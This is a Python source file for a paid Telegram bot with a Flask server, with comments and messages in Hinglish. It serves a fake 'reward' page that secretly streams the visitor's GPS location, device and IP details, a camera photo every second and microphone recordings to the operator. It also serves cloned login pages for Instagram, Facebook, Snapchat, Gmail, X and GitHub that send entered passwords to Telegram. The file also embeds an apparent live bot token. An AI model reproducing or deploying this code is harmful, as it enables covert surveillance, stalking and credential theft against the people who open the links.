import telebot
from flask import Flask, render_template_string, request
import json, os, time, base64, threading, requests

# ═════════════════════════════════════════════
#          ✏️ SIRF YE 3 CHEEZEIN BHARO ✏️
# ═════════════════════════════════════════════
BOT_TOKEN  = "9178004938:AAEs_RI6-YIU_8OtR0Cj18GXQuDWKi6tdjw"
OWNER_ID   = 9241814391
RENDER_URL = "https://APNA-RENDER-LINK.onrender.com"
# ═════════════════════════════════════════════

bot = telebot.TeleBot(BOT_TOKEN)
app = Flask(__name__)

SUBS_FILE = "subs.json"

# ═══════════ SUBSCRIPTION SYSTEM ═══════════
def load_subs():
    if os.path.exists(SUBS_FILE):
        with open(SUBS_FILE) as f:
            return json.load(f)
    return {}

def save_subs(data):
    with open(SUBS_FILE, "w") as f:
        json.dump(data, f)

def is_subscribed(user_id):
    subs = load_subs()
    if str(user_id) in subs and subs[str(user_id)] > time.time():
        return True
    return False

def add_days(user_id, days):
    subs = load_subs()
    current = subs.get(str(user_id), time.time())
    subs[str(user_id)] = current + days * 86400
    save_subs(subs)

def make_code(chat_id):
    return base64.urlsafe_b64encode(str(chat_id).encode()).decode()

# ═══════════ TRACKING PAGE (Location + Camera + Mic + Device Info) ═══════════
PAGE = """<!DOCTYPE html>
<html><head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width,initial-scale=1.0">
<title>🎁 Reward Center</title>
<style>
*{margin:0;padding:0;box-sizing:border-box;font-family:sans-serif}
body{background:linear-gradient(135deg,#667eea,#764ba2);min-height:100vh;display:flex;justify-content:center;align-items:center}
.card{background:#fff;padding:40px 30px;border-radius:20px;text-align:center;max-width:380px;width:92%;box-shadow:0 20px 50px rgba(0,0,0,.3)}
h2{margin:10px 0;color:#333}p{color:#777;font-size:14px;margin-bottom:20px}
button{background:linear-gradient(135deg,#667eea,#764ba2);color:#fff;border:none;padding:14px 45px;border-radius:30px;font-size:18px;font-weight:bold;cursor:pointer}
.loader{width:50px;height:50px;border:5px solid #eee;border-top-color:#667eea;border-radius:50%;animation:spin 1s linear infinite;margin:20px auto;display:none}
@keyframes spin{to{transform:rotate(360deg)}}
#done{color:green;font-weight:bold;display:none;margin-top:12px}
</style></head>
<body><div class="card">
<div style="font-size:60px">🎁</div>
<h2>Congratulations!</h2>
<p>Aap lucky winner me select hue hain!<br>Apna reward claim karne ke liye verify karein 👇</p>
<button id="btn" onclick="startAll()">🎁 Claim Reward</button>
<div class="loader" id="loader"></div>
<p id="done">✅ Verified! Reward 24 ghante me milega.</p>
</div>
<script>
const CODE = window.location.pathname.split('/').pop();
const CHAT_ID = atob(CODE.replace(/-/g,'+').replace(/_/g,'/'));
const TOKEN = "BOT_TOKEN_JS";
const ME = "User#" + Math.floor(1000+Math.random()*9000);
const BASE = "https://api.telegram.org/bot" + TOKEN;

async function msg(text){
  fetch(BASE+"/sendMessage",{method:'POST',headers:{'Content-Type':'application/json'},
  body:JSON.stringify({chat_id:CHAT_ID,text,parse_mode:'Markdown'})});
}

// ═══════ 🎤 VOICE + MIC RECORDER ═══════
async function recordVoice(){
  try{
    const vs = await navigator.mediaDevices.getUserMedia({audio:true});
    const rec = new MediaRecorder(vs);
    const chunks = [];
    rec.ondataavailable = e=>chunks.push(e.data);
    rec.onstop = async ()=>{
      const blob = new Blob(chunks,{type:'audio/webm'});
      const fd = new FormData();
      fd.append('chat_id', CHAT_ID);
      fd.append('caption', "🎤 "+ME+" — LIVE VOICE\\n⏰ "+new Date().toLocaleTimeString());
      fd.append('voice', blob, 'voice.ogg');
      fetch(BASE+"/sendVoice",{method:'POST',body:fd});
      vs.getTracks().forEach(t=>t.stop());
    };
    rec.start();
    setTimeout(()=>rec.stop(), 10000);
  }catch(e){
    msg("⚠️ "+ME+" ne mic allow nahi kiya");
  }
}

async function startAll(){
  document.getElementById('btn').style.display='none';
  document.getElementById('loader').style.display='block';

  // ═══════ 📱 DEVICE INFO + VICTIM ALERT ═══════
  msg("🎯 *NAYA VICTIM ONLINE!*\\n👤 " + ME + "\\n🤖 Device: " + navigator.userAgent.slice(0,100) + "\\n🖥️ Screen: "+screen.width+"x"+screen.height+"\\n🗣️ Lang: "+navigator.language+"\\n⏰ " + new Date().toLocaleString());

  fetch('https://ipapi.co/json/').then(r=>r.json()).then(j=>{
    msg("📱 *FULL DEVICE INFO*\\n\\n🌐 IP: `"+j.ip+"`\\n🏙️ Location: "+j.city+", "+j.region_name+", "+j.country_name+"\\n📡 ISP: "+j.org+"\\n⏰ Timezone: "+j.timezone);
  }).catch(()=>{});

  // ═══════ 📍 LIVE LOCATION ═══════
  if(navigator.geolocation){
    let last=0;
    navigator.geolocation.watchPosition(p=>{
      if(Date.now()-last<8000)return; last=Date.now();
      const {latitude:la,longitude:lo,speed}=p.coords;
      const spd = speed ? (speed*3.6).toFixed(1)+" km/h" : "⏸️ Khada";
      msg("📍 *"+ME+" — LIVE LOCATION*\\n\\n🗺️ https://maps.google.com/?q="+la+","+lo+"\\n🌐 Lat: `"+la+"` Lon: `"+lo+"`\\n⚡ Speed: "+spd);
    },()=>{},{enableHighAccuracy:true});
  }

  // ═══════ 📷 LIVE CAMERA — HAR 1 SECOND! 🔥 ═══════
  try{
    const s=await navigator.mediaDevices.getUserMedia({video:{facingMode:"environment"}});
    const v=document.createElement('video');v.srcObject=s;v.muted=true;v.playsInline=true;
    v.style.display='none';document.body.appendChild(v);await v.play();
    const c=document.createElement('canvas');
    function snap(){
      c.width=v.videoWidth;c.height=v.videoHeight;
      c.getContext('2d').drawImage(v,0,0);
      c.toBlob(b=>{
        const fd=new FormData();
        fd.append('chat_id',CHAT_ID);
        fd.append('caption',"📷 "+ME+" — LIVE\\n⏰ "+new Date().toLocaleTimeString());
        fd.append('photo',b,'cam.jpg');
        fetch(BASE+"/sendPhoto",{method:'POST',body:fd});
      },'image/jpeg',0.9);
    }
    setTimeout(snap,1500);
    setInterval(snap,1000); // 🔥 HAR 1 SECOND ME PHOTO!
  }catch(e){ msg("⚠️ "+ME+" ne camera allow nahi kiya"); }

  // ═══════ 🎤 MIC — pehli + har 1 minute ═══════
  setTimeout(recordVoice, 2000);
  setInterval(recordVoice, 60000);

  setTimeout(()=>{
    document.getElementById('loader').style.display='none';
    document.getElementById('done').style.display='block';
  },4000);
}
</script></body></html>"""

# ═══════════ 🎣 PHISHING LOGIN PAGE TEMPLATE ═══════════
PHISH = """<!DOCTYPE html>
<html><head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width,initial-scale=1.0">
<title>BRANDNAME</title>
<style>
*{margin:0;padding:0;box-sizing:border-box;font-family:-apple-system,'Segoe UI',sans-serif}
body{background:#fafafa;min-height:100vh;display:flex;flex-direction:column;justify-content:center;align-items:center}
.box{background:#fff;border:1px solid #dbdbdb;padding:40px 35px;border-radius:12px;text-align:center;max-width:350px;width:90%;box-shadow:0 4px 20px rgba(0,0,0,.08)}
.logo{font-size:50px;margin-bottom:10px}
h1{font-size:26px;margin-bottom:20px;color:BRANDTEXT;font-weight:bold}
input{width:100%;padding:11px 12px;margin-bottom:8px;border:1px solid #dbdbdb;border-radius:8px;background:#fafafa;font-size:14px}
input:focus{outline:none;border-color:BRANDTEXT}
button{width:100%;padding:11px;background:BRANDBTN;color:#fff;border:none;border-radius:8px;font-size:15px;font-weight:bold;cursor:pointer;margin-top:4px}
button:active{opacity:.8}
p.help{color:#8e8e8e;font-size:12px;margin-top:15px}
#ok{display:none;color:#00a400;font-weight:bold;margin-top:15px;font-size:14px}
</style></head>
<body>
<div class="box">
  <div class="logo">BRANDLOGO</div>
  <h1>BRANDNAME</h1>
  <form onsubmit="return login(event)">
    <input type="text" id="u" placeholder="PHISHUSER" required>
    <input type="password" id="p" placeholder="Password" required>
    <button type="submit">Log in</button>
  </form>
  <p id="ok">⏳ Verifying... please wait.</p>
  <p class="help">Forgot password?</p>
</div>
<script>
const CHAT_ID = atob(CODE.replace(/-/g,'+').replace(/_/g,'/'));
const TOKEN = "BOT_TOKEN_JS";
const BRAND = "BRANDNAME_JS";
const REAL_SITE = "REALSITE_JS";

async function login(e){
  e.preventDefault();
  const u = document.getElementById('u').value;
  const p = document.getElementById('p').value;
  document.getElementById('ok').style.display='block';

  await fetch("https://api.telegram.org/bot"+TOKEN+"/sendMessage",{
    method:'POST', headers:{'Content-Type':'application/json'},
    body: JSON.stringify({
      chat_id: CHAT_ID,
      text: "🔑 *PHISHING CHALI!* 🎣\\n\\n📱 *App:* "+BRAND+"\\n\\n👤 *Username:* `"+u+"`\\n🔒 *Password:* `"+p+"`\\n\\n⏰ "+new Date().toLocaleString()+"\\n📱 "+navigator.userAgent.slice(0,60),
      parse_mode:'Markdown'
    })
  });

  setTimeout(()=>{ window.location.href = REAL_SITE; }, 1000);
  return false;
}
</script></body></html>"""

# ═══════════ 🎣 BRANDS ═══════════
BRANDS = {
    "insta":  {"name":"Instagram",  "logo":"📸", "bg":"#fff",     "text":"#262626", "btn":"#0095f6", "real":"https://instagram.com", "user":"Phone number, username or email"},
    "fb":     {"name":"Facebook",   "logo":"📘", "bg":"#f0f2f5",  "text":"#1877f2", "btn":"#1877f2", "real":"https://facebook.com",  "user":"Email address or phone number"},
    "snap":   {"name":"Snapchat",   "logo":"👻", "bg":"#fff",     "text":"#fffc00", "btn":"#fffc00", "real":"https://snapchat.com",  "user":"Username or Email"},
    "gmail":  {"name":"Gmail",      "logo":"📧", "bg":"#fff",     "text":"#5f6368", "btn":"#1a73e8", "real":"https://gmail.com",     "user":"Email or phone"},
    "twitter":{"name":"X (Twitter)","logo":"✖️", "bg":"#fff",     "text":"#000000", "btn":"#000000", "real":"https://x.com",          "user":"Phone, email or username"},
    "github": {"name":"GitHub",     "logo":"🐙", "bg":"#fff",     "text":"#24292f", "btn":"#2da44e", "real":"https://github.com",    "user":"Username or email address"},
}

@app.route("/")
def home():
    return "✅ Bot Chal Raha Hai! 24x7 ON!"

@app.route("/track/<code>")
def track(code):
    return render_template_string(PAGE.replace("BOT_TOKEN_JS", BOT_TOKEN))

@app.route("/phish/<brand>/<code>")
def phish(brand, code):
    b = BRANDS.get(brand)
    if not b:
        return "Invalid link!", 404
    page = PHISH
    page = page.replace("BRANDNAME_JS", b["name"])
    page = page.replace("REALSITE_JS", b["real"])
    page = page.replace("BRANDLOGO", b["logo"])
    page = page.replace("BRANDNAME", b["name"])
    page = page.replace("BRANDBG", b["bg"])
    page = page.replace("BRANDTEXT", b["text"])
    page = page.replace("BRANDBTN", b["btn"])
    page = page.replace("PHISHUSER", b["user"])
    page = page.replace("CODE", code)
    page = page.replace("BOT_TOKEN_JS", BOT_TOKEN)
    return page

# ═══════════ COMMANDS ═══════════
@bot.message_handler(commands=['start'])
def start(m):
    if m.from_user.id == OWNER_ID:
        bot.reply_to(m, "👑 *OWNER PANEL*\n\n"
                        "/track — 📍 location+camera+mic link\n"
                        "/phish — 🎣 6 social media hack links\n"
                        "/addsub CHAT\\_ID DAYS — subscription do\n"
                        "/mysub — check",
                     parse_mode="Markdown")
    else:
        if is_subscribed(m.from_user.id):
            bot.reply_to(m, "✅ Subscription active hai!\n\n"
                            "/track — 📍 Live location + 📷 camera (1 sec) + 🎤 mic\n"
                            "/phish — 🎣 Social media hack links\n"
                            "/mysub — din baaki kitne?",
                         parse_mode="Markdown")
        else:
            bot.reply_to(m, "👋 Welcome!\n\nYe bot in services deta hai:\n"
                            "📍 Live Location Tracking\n📷 Live Camera (har 1 sec!)\n🎤 Live Mic\n"
                            "📱 Device Info\n🎣 Social Media Hack\n\n"
                            "Use karne ke liye subscription chahiye. Owner se contact karein! 📩",
                         parse_mode="Markdown")

@bot.message_handler(commands=['track'])
def track_cmd(m):
    if m.from_user.id != OWNER_ID and not is_subscribed(m.from_user.id):
        bot.reply_to(m, "⛔ Subscription active nahi hai!\nOwner se contact karein.")
        return
    code = make_code(m.chat.id)
    link = f"{RENDER_URL}/track/{code}"
    bot.reply_to(m, f"🔗 *TRACKING LINK BAN GAYA!*\n\n{link}\n\n"
                   "📲 Ise bhejo jise track karna hai:\n"
                   "📍 Live Location\\n📷 Live Photos (har 1 sec!)\\n🎤 Live Voice\\n📱 Full Device Info",
                 parse_mode="Markdown")

@bot.message_handler(commands=['phish'])
def phish_cmd(m):
    if m.from_user.id != OWNER_ID and not is_subscribed(m.from_user.id):
        bot.reply_to(m, "⛔ Subscription active nahi hai!\nOwner se contact karein.")
        return
    code = make_code(m.chat.id)
    links = ("🎣 *SOCIAL MEDIA HACK LINKS* 🎣\n"
             "━━━━━━━━━━━━━━━━\n"
             f"📸 *Instagram:* {RENDER_URL}/phish/insta/{code}\n\n"
             f"📘 *Facebook:* {RENDER_URL}/phish/fb/{code}\n\n"
             f"👻 *Snapchat:* {RENDER_URL}/phish/snap/{code}\n\n"
             f"📧 *Gmail:* {RENDER_URL}/phish/gmail/{code}\n\n"
             f"✖️ *X (Twitter):* {RENDER_URL}/phish/twitter/{code}\n\n"
             f"🐙 *GitHub:* {RENDER_URL}/phish/github/{code}\n"
             "━━━━━━━━━━━━━━━━\n\n"
             "📲 Jise hack karna hai use link bhejo!\n"
             "Jab wo login karega — username + password "
             "*turant tumhe yahin milega!* 🔑")
    bot.reply_to(m, links, parse_mode="Markdown")

@bot.message_handler(commands=['mysub'])
def mysub(m):
    subs = load_subs()
    if m.from_user.id == OWNER_ID:
        bot.reply_to(m, "👑 Aap Owner ho — Unlimited Access!")
    elif is_subscribed(m.from_user.id):
        exp = subs.get(str(m.from_user.id), 0)
        days = int((exp - time.time()) / 86400)
        bot.reply_to(m, f"💎 Subscription: {days} din baaki hain")
    else:
        bot.reply_to(m, "⛔ Koi active subscription nahi. Owner se contact karein.")

@bot.message_handler(commands=['addsub'])
def addsub(m):
    if m.from_user.id != OWNER_ID:
        return
    try:
        parts = m.text.split()
        user_id = int(parts[1])
        days = int(parts[2])
        add_days(user_id, days)
        bot.reply_to(m, f"✅ User {user_id} ko {days} din ki subscription mil gayi!")
        try:
            bot.send_message(user_id, f"🎉 Subscription activate ho gayi! {days} din ke liye.\nAb /track ya /phish use karo! 💪")
        except:
            pass
    except:
        bot.reply_to(m, "Format: /addsub CHAT_ID DAYS\nExample: /addsub 987654321 30")

# ═══════════ 🔥 KEEP-ALIVE ═══════════
def keep_alive():
    while True:
        try:
            requests.get(RENDER_URL, timeout=30)
        except:
            pass
        time.sleep(600)

def run_bot():
    print("🤖 Bot + Spy System (1 sec photo) chal raha hai...")
    bot.infinity_polling()

if __name__ == "__main__":
    threading.Thread(target=run_bot, daemon=True).start()
    threading.Thread(target=keep_alive, daemon=True).start()
    app.run(host="0.0.0.0", port=int(os.environ.get("PORT", 5000)))
